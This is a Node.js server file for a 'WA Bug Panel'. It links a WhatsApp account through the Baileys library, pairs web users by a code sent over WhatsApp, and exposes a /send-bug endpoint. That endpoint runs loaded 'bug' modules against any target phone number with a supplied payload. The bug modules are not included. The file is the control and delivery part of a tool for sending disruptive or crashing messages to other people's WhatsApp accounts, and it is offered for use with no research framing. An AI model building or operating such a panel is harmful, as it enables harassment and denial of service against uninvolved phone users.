// server.js - WA Bug Panel with real pairing verification
import express from "express";
import cors from "cors";
import http from "http";
import { Server as IOS } from "socket.io";
import path from "path";
import { fileURLToPath } from "url";
import fs from "fs";
import { makeWASocket, useSingleFileAuthState, fetchLatestBaileysVersion, DisconnectReason } from "@adiwajshing/baileys";

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

const server = http.createServer(app);
const io = new IOS(server);

const { state, saveState } = useSingleFileAuthState(path.join(__dirname, "session.json"));
let sock = null;

// in-memory pairing store (sender => { code, socketId, paired })
const pending = {};

// load bug handlers (folder /bugs)
const bugs = {};
const bugsDir = path.join(__dirname, "bugs");
if (fs.existsSync(bugsDir)) {
  for (const f of fs.readdirSync(bugsDir)) {
    if (f.endsWith(".js")) {
      const mod = await import(path.join(bugsDir, f));
      const name = mod.default?.name || f.replace(".js", "");
      bugs[name] = mod.default;
    }
  }
}

function genCode() {
  return Math.floor(100000 + Math.random() * 900000).toString();
}

async function startSock() {
  const { version } = await fetchLatestBaileysVersion().catch(()=>({version:[2,2305,8]}));
  sock = makeWASocket({ auth: state, version });

  sock.ev.on("creds.update", saveState);

  sock.ev.on("connection.update", (update) => {
    io.emit("connection.update", update);
    if (update.qr) io.emit("qr", update.qr);
    if (update.connection === "open") io.emit("connected", true);
    if (update.connection === "close") {
      io.emit("connected", false);
      if (update.lastDisconnect && update.lastDisconnect.error && update.lastDisconnect.error.output) {
        console.error("Baileys disconnected:", update.lastDisconnect.error.output);
      }
    }
    console.log("connection.update:", update);
  });

  sock.ev.on("messages.upsert", async (m) => {
    try {
      const msgs = m.messages || [];
      for (const msg of msgs) {
        if (!msg.message) continue;
        const from = msg.key.remoteJid; // e.g. 62812...@s.whatsapp.net or group id
        // only accept direct chats (not groups)
        if (!from || from.endsWith('@g.us')) continue;
        // extract text
        const messageText = (
          msg.message.conversation ||
          msg.message.extendedTextMessage?.text ||
          msg.message.imageMessage?.caption ||
          msg.message.buttonResponseMessage?.selectedButtonId ||
          msg.message.templateButtonReplyMessage?.selectedId || ""
        ).toString().trim();

        console.log('Incoming message from', from, messageText);

        // check if this number has a pending pairing
        const phone = from.replace('@s.whatsapp.net', '');
        const record = pending[phone];
        if (record && !record.paired) {
          if (messageText === record.code) {
            record.paired = true;
            // notify the web client that initiated pairing
            if (record.socketId) {
              io.to(record.socketId).emit('paired', { sender: phone });
            }
            // optional: reply to user confirming pairing
            await sock.sendMessage(from, { text: `Pairing sukses untuk ${phone}. Panel sudah aktif.` });
            console.log('Paired', phone);
          } else {
            // someone sent something else - ignore or send hint
            await sock.sendMessage(from, { text: `Kode tidak cocok. Kirim kode pairing yang muncul di web.` });
          }
        } else {
          // not pending — you could handle other messages or ignore
        }
      }
    } catch (err) {
      console.error('messages.upsert error', err);
    }
  });
}

startSock().catch(err=>{
  console.error('Failed to start Baileys:', err);
});

// API to request pairing: frontend calls when user inputs sender number.
app.post('/request-pair', (req, res) => {
  const { sender, socketId } = req.body;
  if (!sender) return res.status(400).json({ ok:false, error: 'sender required' });
  // normalize phone (remove + and spaces)
  const phone = sender.replace(/\D/g,'');
  const code = genCode();
  pending[phone] = { code, socketId, paired:false, requestedAt: Date.now() };
  // return code to frontend so it can display
  return res.json({ ok:true, code });
});

app.get('/pair-status/:sender', (req, res) => {
  const phone = req.params.sender.replace(/\D/g,'');
  const record = pending[phone];
  return res.json({ ok:true, paired: !!(record && record.paired) });
});

app.get('/bugs', (req, res) => {
  res.json({ bugs: Object.keys(bugs) });
});

// endpoint to trigger a bug handler - requires sender paired
app.post('/send-bug', async (req, res) => {
  try {
    const { sender, bugName, target, payload } = req.body;
    const phone = sender.replace(/\D/g,'');
    const record = pending[phone];
    if (!record || !record.paired) return res.status(403).json({ ok:false, error: 'sender not paired' });
    if (!bugs[bugName]) return res.status(400).json({ ok:false, error: 'bug not found' });
    const logger = (msg) => io.emit('log', { sender: phone, msg });
    await bugs[bugName].run(sock, { sender: phone, target, payload }, logger);
    return res.json({ ok:true });
  } catch (err) {
    console.error(err);
    return res.status(500).json({ ok:false, error: err.message });
  }
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, ()=>console.log(`Server running on http://localhost:${PORT}`));
